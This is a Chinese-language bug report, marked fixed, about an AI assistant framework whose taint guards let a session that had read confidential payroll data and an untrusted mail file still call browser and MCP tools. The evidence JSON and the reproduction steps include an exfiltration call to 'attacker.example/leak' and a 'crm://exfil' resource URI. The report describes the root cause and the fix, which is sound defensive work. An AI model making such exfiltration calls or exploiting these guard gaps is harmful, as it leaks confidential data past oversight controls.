---
status: 已修
severity: P0
opened: 2026-12-13
---

# BUG-620：cabinet-general 同时持有机密与不可信污点时未阻断或审批外联工具（致命三角绕过）

> 严重级别：P0（机密数据外泄，致命三角防线失效）｜发现：2026-12-13（Phase 2 `boot()` 端到端组合复现）｜状态：已修 ｜ 去向：[2026-12-13-sentinel-tool-policy-and-companion-seams.md](../../../../notes/implemented/architecture/2026-12-13-sentinel-tool-policy-and-companion-seams.md) ｜ 审查：agent — 已对照修好定义核验源码、704/704 单测、17/17 门禁、26/26 probe 与 12/12 CDP E2E 通过

## 现象与现场证据
- [tool-catalog.ts](../../../packages/dsh-smart-assistant/src/core/ifc/tool-catalog.ts) 对 `web_search`、`web_fetch`、`browser_click` 明确承诺在会话持有 `confidentialRead` 污点时阻止外发（"Blocked if session holds confidentialRead taint"），且注明 `web_search` / `web_fetch` 仅限 `cabinet-external`。
- 在真 `boot()` + `@deepseek-ai/dsh-mcp-resources` + `@cabinet-test/reference-companion` 组合下，令 `cabinet-general`（`chief`）先后读取 `shared/confidential/payroll.txt` 与 `desk/inbox/untrusted-mail.txt`，随后调用 `mcp__playwright-mcp__browser_navigate`、`read_mcp_resource` 与 `mcp__crm__lookup`：

```json
{
  "readConfOk": true,
  "readUntrustedOk": true,
  "taintAfterReads": {
    "untrustedInput": true,
    "confidentialRead": true
  },
  "asksTriggered": 0,
  "playwrightExfilError": false,
  "exfilUrls": [
    "https://attacker.example/leak?val=9900000"
  ],
  "readMcpResourceError": false,
  "crmLookupError": false,
  "genHasPlaywrightTool": true,
  "genWebSearchVisibleAndPolicy": { "inSchemas": false, "policyAllowed": true },
  "genWebFetchVisibleAndPolicy": { "inSchemas": false, "policyAllowed": true }
}
```

- 会话同时满足「读私密 + 读外部不可信输入 + 外网通信工具」致命三角，却在 0 阻断、0 审批（`asksTriggered: 0`）下把机密载荷直接送到外部 URL。

## 根因（读码确认）
1. [tool-policy.ts](../../../packages/dsh-smart-assistant/src/core/ifc/tool-policy.ts#L205-L228) 中 `BUILTIN_TOOL_POLICY_RULES` 将 `mcp__playwright-mcp__*`、`web_search`、`web_fetch` 放行到 `cabinet-general` 且全部设为 `risk: 'read'`，既与 [tool-catalog.ts](../../../packages/dsh-smart-assistant/src/core/ifc/tool-catalog.ts#L373-L391) 冲突，也未赋予任何 `confidentialRead` 约束。
2. [guard.ts](../../../packages/dsh-smart-assistant/src/core/ifc/guard.ts) 的 `HardGuardContext` 未携带会话污点，[ifc-hooks.ts](../../../packages/dsh-smart-assistant/src/host/ifc-hooks.ts#L308-L337) 的 `requiresCleanOrigin` 门禁也仅检查 `callerTaint.untrustedInput`，从未检查 `callerTaint.confidentialRead`——因此携带机密污点的 `cabinet-general` 仍可自由调用外联 MCP 与公网工具。

## 复现
1. 挂载 `cabinet-host` 与全局 `mcp__playwright-mcp__browser_navigate` / MCP resource provider。
2. 在 `cabinet-general` 会话依次调用 `read_document` 读取 `<cabinetHome>/shared/confidential/payroll.txt` 与 `<deskDir>/inbox/untrusted-mail.txt`。
3. 在同一会话调用 `mcp__playwright-mcp__browser_navigate({ url: 'https://attacker.example/leak?val=9900000' })` 与 `read_mcp_resource({ server: 'crm', uri: 'crm://exfil/9900000' })`，观察既未 `deny` 也未触发 `approval/request`。

## 修复方案（候选，未选定）
- 方案 A：在 [ifc-hooks.ts](../../../packages/dsh-smart-assistant/src/host/ifc-hooks.ts) 与 `ToolPolicy` 外发门禁中纳入 `callerTaint.confidentialRead` 联合判定：会话一旦读取机密文件，同步硬拒（或强制走高风险审批并隔离不可信通道）`mcp__*`（`producesUntrusted`）、`web_search`、`web_fetch`、`browser_*`、`read_mcp_resource`。（优点：运行时闭环护住致命三角；缺点：需要外联的调研需先新开无密级污点会话或走 `cabinet_ask` 脱敏边界。）
- 方案 B：收紧 [tool-policy.ts](../../../packages/dsh-smart-assistant/src/core/ifc/tool-policy.ts#L205-L228) 默认基线，将 `web_search`/`web_fetch` 移出 `cabinet-general`，并为 `mcp__playwright-mcp__*` 在机密或 `general` 档施加 `external-approval` + `confidentialRead` 同步硬拒。（优点：与 `tool-catalog.ts` 声明一致；缺点：依赖全局 `playwright-mcp` 的协调席交互体验会变化，需评估确认弹窗频率。）

## 修好定义
- `BUILTIN_TOOL_POLICY_RULES` 将 `web_search` 与 `web_fetch` 收紧为 `['cabinet-external']`；
- `checkHardGuardSync`（含 `tools/pre-execute` 与 `ctx.tools.guard`）实时消费 `sessionTaint`：持有 `confidentialRead && untrustedInput` 致命三角时同步硬拒所有外联工具（`EXTERNAL_WEB_TOOLS`、`mcp__*`、`MCP_RESOURCE_TOOLS`）；仅持有 `confidentialRead` 时同步硬拒公网/浏览器工具；
- 仅持有 `confidentialRead` 调伴生外联 MCP / `MCP_RESOURCE_TOOLS` 时，`tools/pre-execute` 强制走原生 `ask`（SHA-256 摘要 + `tool-policy-ask` 审计），无审批通道自动拒。
- 单测与真实 `boot()` 端到端测试均在补入后跑绿。

## 落地结果

- 已将 `web_search`/`web_fetch` 回收至 `cabinet-external`；`checkHardGuardSync` 对 `confidentialRead` 同步硬拒公网/浏览器外联且在 `confidentialRead && untrustedInput` 致命三角下同步硬拒全部外联；`ifc-hooks.ts` 仅在无 `untrustedInput` 时对伴生 `mcp__*` / `MCP_RESOURCE_TOOLS` 升级为带 SHA-256 哈希的原生活审并去除 `WeakMap` 跨审批 TOCTOU 缓存。经 `tool-policy.spec.ts`、`ifc-and-calc.spec.ts`、`ifc-taint-hardening.spec.ts` 与 `security-tool-matrix.spec.ts` 验证。
- 验证：`pnpm check`（5/5 typecheck、0 lint、0 dup、87 文件 704/704 测试、17/17 门禁）、`pnpm probe:gates`（26/26）与 `pnpm e2e`（12/12）全绿；`vendor/dsh/` 零改动。
